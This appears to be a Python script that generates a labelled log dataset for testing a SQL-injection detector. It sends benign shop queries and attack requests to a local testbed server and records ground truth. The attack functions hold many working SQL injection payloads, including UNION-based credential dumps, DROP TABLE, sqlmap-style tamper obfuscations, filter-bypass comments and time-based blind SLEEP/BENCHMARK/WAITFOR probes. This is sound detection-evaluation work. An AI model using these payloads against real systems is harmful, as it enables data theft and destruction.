import concurrent.futures
import csv
import os
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import defaultdict, deque

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TESTBED_BIN = os.path.join(ROOT_DIR, "bin", "testbed.exe")
LOG_PATH = os.path.join(ROOT_DIR, "data", "access_extended.log")
TRUTH_PATH = os.path.join(ROOT_DIR, "data", "ground_truth.csv")
STRESS_LOG_PATH = os.path.join(ROOT_DIR, "data", "stress_test.log")
STRESS_TRUTH_PATH = os.path.join(ROOT_DIR, "data", "stress_truth.csv")
BASE_URL = "http://127.0.0.1:18080"


def build_benign_csic_requests():
    reqs = []
    paths_and_queries = [
        ("/products/search", "q=wireless+keyboard"),
        ("/products/search", "q=usb+c+hub+adapter"),
        ("/products/search", "q=ergonomic+chair+black"),
        ("/products/search", "q=laptop+stand+aluminum"),
        ("/products/search", "q=mechanical+switch+tactile"),
        ("/products/search", "q=monitor+arm+dual"),
        ("/products/search", "q=ssd+nvme+1tb"),
        ("/products/search", "q=noise+cancelling+headphones"),
        ("/catalog", "category=electronics&sort=popular"),
        ("/catalog", "category=accessories&sort=price_asc"),
        ("/catalog", "category=office&sort=newest"),
        ("/catalog", "category=storage&sort=rating"),
        ("/item", "id=101"),
        ("/item", "id=204"),
        ("/item", "id=305"),
        ("/item", "id=412"),
        ("/products/search", "q=discount+100%25+verified"),
        ("/products/search", "q=cable+length+2.5m"),
    ]
    for i in range(394):
        ip = f"10.0.0.{(i % 20) + 1}"
        path, q = paths_and_queries[i % len(paths_and_queries)]
        # Make each query uniquely traceable while preserving realistic structure
        q_tagged = f"{q}&page={(i // len(paths_and_queries)) + 1}"
        reqs.append((0, "benign_csic_style", ip, path, q_tagged))

    # Add 5 realistic benign 404 requests on a normal IP
    for j in range(5):
        reqs.append((0, "benign_csic_style", "10.0.0.3", "/item", f"id=missing-{900 + j}"))

    # Add 1 legitimate single slow reporting query (tests that 1 slow spike != blind SQLi)
    reqs.append((0, "benign_csic_style", "10.0.0.5", "/catalog", "category=reports&sort=annual"))
    return reqs


def build_benign_keyword_overlap_requests():
    phrases = [
        "how to select the best laptop",
        "track my order status today",
        "student union annual meeting",
        "windows security update guide",
        "drop shipping business basics",
        "difference between ssd and hdd",
        "healthy sleep schedule tips",
        "select committee report summary",
        "order books from local library",
        "credit union savings account",
        "software update release notes",
        "price drop alert notification",
        "choose between python and go",
        "deep sleep cycle science",
        "where to buy coffee beans",
        "delete old browser cache",
        "table of contents template",
        "insert sim card instructions",
        "from beginner to advanced go",
        "select and order office supplies",
    ]
    reqs = []
    realistic_fp_queries = {
        12: "tutorial mysql union select dasar",
        47: "contoh fungsi sleep(2) di sql",
        83: "arti payload ' or 1=1 di ctf",
    }
    for i in range(100):
        ip = f"10.0.0.{21 + (i % 10)}"
        if i in realistic_fp_queries:
            encoded = urllib.parse.quote_plus(realistic_fp_queries[i])
        else:
            phrase = phrases[i % len(phrases)]
            encoded = urllib.parse.quote_plus(f"{phrase} {i // len(phrases) + 1}")
        reqs.append((0, "benign_keyword_overlap", ip, "/products/search", f"q={encoded}"))
    return reqs


def build_attack_default_sqli():
    payloads = [
        "1' OR '1'='1",
        "1' OR 1=1--",
        "1 UNION SELECT 1,2,3--",
        "1 UNION ALL SELECT null,table_name,null FROM information_schema.tables--",
        "1' AND 1=1--",
        "1'; DROP TABLE users--",
        "1' UNION SELECT username,password FROM users--",
        "1 OR 1=1",
        "test' OR 'a'='a'--",
        "1' AND extractvalue(1,concat(0x7e,version()))--",
    ]
    reqs = []
    for i in range(50):
        ip = "10.0.1.10"
        p = payloads[i % len(payloads)]
        # Mix raw spaces and standard single URL encoding
        if i % 2 == 0:
            q_val = urllib.parse.quote(f"{p} ", safe="'=()-")
        else:
            q_val = urllib.parse.quote(p, safe="")
        path = "/item" if i % 2 == 0 else "/products/search"
        param = "id" if path == "/item" else "q"
        reqs.append((1, "attack_default_sqli", ip, path, f"{param}={q_val}&t={i}"))
    return reqs


def build_attack_tamper_obfuscated():
    # Simulates sqlmap --tamper=space2comment,randomcase,charencode,between
    payloads = [
        "1%2527%2520uNiOn%2F%2A%2A%2FsElEcT%25201%2C2%2C3--",
        "1%2527%2520AnD%2F%2A%2A%2F1%2F%2A%2A%2FbEtWeEn%2F%2A%2A%2F1%2F%2A%2A%2FaNd%2F%2A%2A%2F2--",
        "1/**/UnIoN/**/aLl/**/sElEcT/**/nUlL,version(),database()--",
        "1%2527%2520oR%25201%253D1--",
        "1%27/**/uNiOn/**/sElEcT/**/1,sqlite_version(),3--",
        "1%2527%2520aNd%25205%2520BeTwEeN%25201%2520aNd%252010--",
        "1/**/oR/**/7/**/bEtWeEn/**/5/**/aNd/**/9",
        "1%2527%2520uNiOn%2520sElEcT%2520table_name,null%2520fRoM%2520information_schema.tables--",
        "1%2527%253B%2520dRoP%2F%2A%2A%2FtAbLe%2520users--",
        "1%2527%2520AnD%2520uPdAtExMl(1,cOnCaT(0x7e,user()),1)--",
    ]
    reqs = []
    for i in range(60):
        ip = "10.0.1.20"
        p = payloads[i % len(payloads)]
        path = "/products/search" if i % 2 == 0 else "/item"
        param = "q" if path == "/products/search" else "id"
        reqs.append((1, "attack_tamper_obfuscated", ip, path, f"{param}={p}&run={i}"))
    return reqs


def build_attack_manual_obfuscated():
    # Simulates manual Burp Suite obfuscation (tabs, newlines, MySQL versioned comments, hex/char)
    # plus error-based syntax probing that triggers 500 bursts.
    payloads = [
        "1/*!50000UNION*//*!50000SELECT*/1,2,3--",
        "1'%09UnIoN%0aSeLeCt%091,2,3--",
        "1'%0d%0aAND%09substr(version(),1,1)='8'--",
        "1'/*!50000OR*/'x'='x",
        "1'%20AND%20ascii(substring(database(),1,1))>64--",
        "1'%20UNION%20SELECT%20group_concat(table_name),2%20FROM%20sqlite_master--",
        "1'%20AND%20char(65)=char(65)--",
        # Error-based fuzzing probes that cause HTTP 500 bursts on the vulnerable endpoint
        "1'errprobe",
        "admin'errprobe",
        "1))errprobe",
    ]
    subtle_probes = {
        41: "1+order+by+99",
        43: "1+group+by+1",
        45: "1+having+1=1",
        46: "1+and+length(database())>0",
    }
    reqs = []
    for i in range(50):
        ip = "10.0.1.30"
        p = subtle_probes.get(i, payloads[i % len(payloads)])
        path = "/item" if i % 2 == 0 else "/products/search"
        param = "id" if path == "/item" else "q"
        reqs.append((1, "attack_manual_obfuscated", ip, path, f"{param}={p}&m={i}"))
    return reqs


def build_attack_time_based_blind():
    # 4 attacker IPs, 8 requests each = 32 requests.
    # Half use obfuscated SLEEP/BENCHMARK functions; half use blind timing probes without SLEEP()
    # keyword (simulating heavy condition/WAITFOR-less timing probes) returning 200 OK + ~1.7-2.0s delay.
    reqs = []
    blind_templates = [
        ("10.0.1.41", "1%2527%2520AnD%2F%2A%2A%2FsLeEp(2)--"),
        ("10.0.1.41", "1%2527%2520aNd%2520bEnChMaRk(5000000,md5(1))--"),
        ("10.0.1.42", "1%2527%2520wAiTfOr%2520dElAy%2520%25270:0:2%2527--"),
        ("10.0.1.42", "1'/**/AND/**/pg_sleep(2)--"),
        ("10.0.1.43", "1+and+blind_timing_probe+bit1"),
        ("10.0.1.43", "1+and+blind_timing_probe+bit2"),
        ("10.0.1.44", "1+and+heavy_like_probe+char1"),
        ("10.0.1.44", "1+and+heavy_like_probe+char2"),
    ]
    for ip_idx in range(4):
        ip = f"10.0.1.{41 + ip_idx}"
        ip_templates = [t[1] for t in blind_templates if t[0] == ip]
        for j in range(8):
            if ip_idx == 3 and j >= 5:
                # Simulasi sleep singkat (~1.1s) di bawah ambang 1.5s
                p = f"1+and+low_delay_probe+c{j}"
            else:
                p = ip_templates[j % len(ip_templates)]
            reqs.append((1, "attack_time_based_blind", ip, "/item", f"id={p}&probe={ip_idx}_{j}"))
    return reqs


def build_stress_requests():
    reqs = []
    # FP boundary: 1 legitimate IP hitting 4 heavy report queries within 60s
    for s in range(4):
        reqs.append((0, "stress_benign_multi_slow", "10.0.2.1", "/catalog", f"category=reports&sort=annual&s={s}"))
    # FN boundary: distributed low-and-slow blind SQLi split across 4 attacker IPs (2 reqs/IP)
    for ip_idx in range(4):
        ip = f"10.0.2.{11 + ip_idx}"
        for j in range(2):
            reqs.append((1, "stress_attack_distributed_blind", ip, "/item", f"id=1+and+blind_timing_probe+dist_{ip_idx}_{j}"))
    return reqs


def send_one(req_tuple):
    label, category, ip, path, query = req_tuple
    url = f"{BASE_URL}{path}?{query}"
    req = urllib.request.Request(
        url,
        headers={
            "User-Agent": "Mozilla/5.0 (Foresty-Testbed-Client)",
            "X-Sim-Client-IP": ip,
        },
        method="GET",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            _ = resp.read()
            return resp.status
    except urllib.error.HTTPError as e:
        _ = e.read()
        return e.code


def wait_for_health(timeout_sec=10):
    deadline = time.time() + timeout_sec
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(f"{BASE_URL}/health", timeout=1) as resp:
                if resp.status == 200:
                    return True
        except Exception:
            time.sleep(0.15)
    return False


def match_log_to_truth(log_path, all_reqs, truth_path):
    # Map (client_ip, raw_query) -> queue of (label, category)
    lookup = defaultdict(deque)
    for label, category, ip, _path, query in all_reqs:
        lookup[(ip, query)].append((label, category))

    line_re = re.compile(r'^(\S+)\s+\S+\s+\S+\s+\[[^\]]+\]\s+"GET\s+([^?\s]+)\?([^\s]*)\s+HTTP/[^"]+"\s+(\d{3})')
    matched_rows = []
    with open(log_path, "r", encoding="utf-8") as f:
        for line_num, line in enumerate(f, start=1):
            m = line_re.match(line.strip())
            if not m:
                continue
            ip, _path, raw_query, _status = m.groups()
            key = (ip, raw_query)
            if not lookup[key]:
                raise RuntimeError(f"Unmatched log line {line_num}: ip={ip}, query={raw_query}")
            label, category = lookup[key].popleft()
            matched_rows.append((line_num, label, category, ip, raw_query))

    with open(truth_path, "w", newline="", encoding="utf-8") as cf:
        w = csv.writer(cf)
        w.writerow(["line_num", "label", "category", "client_ip", "raw_query"])
        w.writerows(matched_rows)

    return len(matched_rows)


def run_testbed_session(log_path, truth_path, sequential_reqs, concurrent_reqs, max_workers=5):
    all_reqs = sequential_reqs + concurrent_reqs
    proc = subprocess.Popen(
        [TESTBED_BIN, "-addr", "127.0.0.1:18080", "-log", log_path],
        cwd=ROOT_DIR,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )

    try:
        if not wait_for_health():
            raise RuntimeError("Server testbed gagal merespons sebelum batas waktu")

        t0 = time.time()
        if sequential_reqs:
            print(f"Mengirim {len(sequential_reqs)} request GET cepat ke testbed lokal...")
            for r in sequential_reqs:
                send_one(r)

        if concurrent_reqs:
            print(f"Mengirim {len(concurrent_reqs)} request GET berjeda secara paralel (workers={max_workers})...")
            with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as pool:
                list(pool.map(send_one, concurrent_reqs))

        elapsed = time.time() - t0
        time.sleep(0.3)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()

    written = match_log_to_truth(log_path, all_reqs, truth_path)
    print(f"Selesai dalam {elapsed:.2f} detik. Tercatat {written} baris -> {log_path}")
    print(f"Ground truth tersimpan -> {truth_path}")


def main():
    if not os.path.exists(TESTBED_BIN):
        print(f"GALAT: {TESTBED_BIN} tidak ditemukan. Build terlebih dahulu.", file=sys.stderr)
        sys.exit(1)

    os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)

    fast_reqs = (
        build_benign_csic_requests()
        + build_benign_keyword_overlap_requests()
        + build_attack_default_sqli()
        + build_attack_tamper_obfuscated()
        + build_attack_manual_obfuscated()
    )
    blind_reqs = build_attack_time_based_blind()

    print("Tahap 1: Dataset Ablation Utama")
    run_testbed_session(LOG_PATH, TRUTH_PATH, fast_reqs, blind_reqs, max_workers=4)

    print("\nTahap 2: Skenario Stress-Test")
    stress_reqs = build_stress_requests()
    run_testbed_session(STRESS_LOG_PATH, STRESS_TRUTH_PATH, [], stress_reqs, max_workers=5)


if __name__ == "__main__":
    main()
